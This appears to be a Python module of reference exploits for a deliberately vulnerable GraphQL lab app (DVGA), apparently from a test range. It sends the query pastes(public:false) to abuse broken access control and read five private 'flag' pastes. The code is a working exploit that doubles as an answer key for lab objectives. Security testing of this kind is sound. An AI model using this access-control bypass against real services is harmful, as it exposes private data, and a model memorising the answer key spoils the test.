"""Reference exploits for dvga (M2.6-style): each reads a private paste through the gate using DVGA's
broken access control -- pastes(public:false) returns every private paste to any caller. One fn per
objective; each returns its planted flag. Proofs of reachability, not red's playbook."""

from __future__ import annotations

from typing import Any

_PRIVATE = {"query": "{ pastes(public:false) { title content } }"}


def _read_private(client: Any, title: str) -> str | None:
    response = client.post("/graphql", json=_PRIVATE)
    response.raise_for_status()
    for paste in (response.json().get("data") or {}).get("pastes") or []:
        if paste.get("title") == title:
            return paste.get("content")
    return None


CAPTURES = {
    title: (lambda t: lambda client: _read_private(client, t))(title)
    for title in (
        "private-note-hr",
        "private-note-legal",
        "private-note-finance",
        "private-note-security",
        "private-note-exec",
    )
}
